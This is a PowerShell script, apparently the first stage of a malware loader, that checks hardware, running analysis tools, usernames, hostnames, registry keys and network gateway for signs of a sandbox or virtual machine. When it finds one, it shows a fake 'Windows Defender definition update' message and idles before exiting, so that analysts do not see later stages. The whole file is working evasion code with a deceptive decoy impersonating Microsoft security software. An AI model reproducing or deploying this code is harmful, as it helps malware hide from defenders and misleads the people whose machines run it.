<#
.SYNOPSIS
    Stage 1 - Sandbox & VM Detection
    Identifies virtualized/analysis environments and exits cleanly.
.DESCRIPTION
    Checks for VM artifacts, analysis tools, and environmental anomalies.
    All checks are non-blocking - results are stored for decision making.
#>

function Test-Sandbox {
    <#
    .SYNOPSIS
        Comprehensive sandbox/VM detection
    .DESCRIPTION
        Returns $true if sandbox/VM is detected, $false if clean
    #>
    
    Write-Verbose "[*] Checking for analysis environment..."
    
    $indicators = @()
    
    # ---- HARDWARE CHECKS ----
    
    try {
        $bios = Get-CimInstance -ClassName Win32_BIOS -ErrorAction SilentlyContinue
        if ($bios.SerialNumber -match '^0+$|VMware|VirtualBox|Xen|QEMU|Bochs|Microsoft') {
            $indicators += "BIOS_VIRTUAL_SERIAL"
        }
    } catch {}
    
    try {
        $baseboard = Get-CimInstance -ClassName Win32_BaseBoard -ErrorAction SilentlyContinue
        if ($baseboard.Product -match 'VirtualBox|VMware|Virtual|440BX') {
            $indicators += "MOTHERBOARD_VIRTUAL"
        }
    } catch {}
    
    try {
        $cs = Get-CimInstance -ClassName Win32_ComputerSystem -ErrorAction SilentlyContinue
        if ($cs.Model -match 'VirtualBox|VMware|Virtual|Hyper-V|Virtual Machine|Xen|QEMU') {
            $indicators += "SYSTEM_MODEL_VIRTUAL"
        }
        if ($cs.Manufacturer -match 'VMware|VirtualBox|Microsoft Corporation|Xen') {
            $indicators += "MANUFACTURER_VIRTUAL"
        }
    } catch {}
    
    try {
        $cpuCount = (Get-CimInstance -ClassName Win32_Processor -ErrorAction SilentlyContinue).Count
        if ($cpuCount -lt 2) {
            $indicators += "LOW_CPU_COUNT"
        }
    } catch {}
    
    try {
        $ramGB = (Get-CimInstance -ClassName Win32_ComputerSystem -ErrorAction SilentlyContinue).TotalPhysicalMemory / 1GB
        if ($ramGB -lt 4) {
            $indicators += "LOW_RAM"
        }
    } catch {}
    
    try {
        $disk = Get-CimInstance -ClassName Win32_LogicalDisk -Filter "DeviceID='C:'" -ErrorAction SilentlyContinue
        if ($disk.Size -lt 60GB) {
            $indicators += "SMALL_DISK"
        }
    } catch {}
    
    # ---- PROCESS CHECKS ----
    
    $suspiciousProcesses = @(
        'vmtoolsd', 'vboxservice', 'vboxtray', 'procmon', 'proc_exp',
        'processhacker', 'wireshark', 'dumpcap', 'tcpview', 'dbgview',
        'fakenet', 'apimonitor', 'regmon', 'filemon', 'tcpdump',
        'windbg', 'x64dbg', 'x32dbg', 'ollydbg', 'ida64', 'ida',
        'ghidra', 'radare2', 'dnspy', 'httpanalyzer', 'burpsuite',
        'fiddler', 'charles', 'sysmon', 'autoruns', 'autorunsc'
    )
    
    try {
        $runningProcs = Get-Process | Select-Object -ExpandProperty ProcessName
        $matches = $suspiciousProcesses | Where-Object { $runningProcs -contains $_ }
        if ($matches) {
            $indicators += "ANALYSIS_TOOLS_FOUND:$($matches -join ',')"
        }
    } catch {}
    
    # ---- USER CHECKS ----
    
    try {
        $username = [Environment]::UserName
        $suspiciousUsers = @('admin', 'user', 'test', 'sandbox', 'malware', 'analysis', 'vmuser')
        if ($suspiciousUsers -contains $username.ToLower()) {
            $indicators += "SUSPICIOUS_USERNAME"
        }
    } catch {}
    
    # ---- REGISTRY CHECKS ----
    
    try {
        if (Test-Path 'HKLM:\SOFTWARE\Oracle\VirtualBox Guest Additions') {
            $indicators += "VIRTUALBOX_GUEST_ADDITIONS"
        }
    } catch {}
    
    try {
        if (Test-Path 'HKLM:\SOFTWARE\VMware, Inc.\VMware Tools') {
            $indicators += "VMWARE_TOOLS"
        }
    } catch {}
    
    # ---- NETWORK CHECKS ----
    
    try {
        $computerName = [Environment]::MachineName
        if ($computerName -match 'sandbox|malware|analysis|virus|test|sample') {
            $indicators += "SUSPICIOUS_HOSTNAME"
        }
    } catch {}
    
    $defaultGateway = (Get-NetRoute -DestinationPrefix '0.0.0.0/0' -ErrorAction SilentlyContinue | 
        Select-Object -First 1).NextHop
    if ($defaultGateway -eq '10.0.2.1' -or $defaultGateway -eq '10.0.2.2') {
        $indicators += "VIRTUAL_NETWORK_GATEWAY"
    }
    
    # ---- SCORE AND RETURN ----
    
    if ($indicators.Count -gt 0) {
        Write-Verbose "[*] Sandbox indicators found: $($indicators.Count)"
        Write-Verbose "[*] $($indicators -join ', ')"
        return $true, $indicators
    }
    
    Write-Verbose "[*] Environment appears clean - no sandbox indicators"
    return $false, @()
}

function Invoke-Decoy {
    <#
    .SYNOPSIS
        Executes benign decoy behavior to fool sandboxes
    #>
    
    Write-Host "Windows Defender definition update in progress..."
    Write-Host "Please do not turn off your computer."
    
    $duration = Get-Random -Minimum 30 -Maximum 120
    $endTime = [DateTime]::UtcNow.AddSeconds($duration)
    
    while ([DateTime]::UtcNow -lt $endTime) {
        $null = Get-CimInstance -ClassName Win32_OperatingSystem -ErrorAction SilentlyContinue
        $null = Get-CimInstance -ClassName Win32_Process -ErrorAction SilentlyContinue
        Start-Sleep -Seconds 5
    }
    
    Write-Host "Update completed successfully."
    exit 0
}

# Auto-execute
$sandboxDetected, $indicators = Test-Sandbox
if ($sandboxDetected) {
    Write-Verbose "[*] Sandbox detected - triggering decoy"
    Invoke-Decoy
}
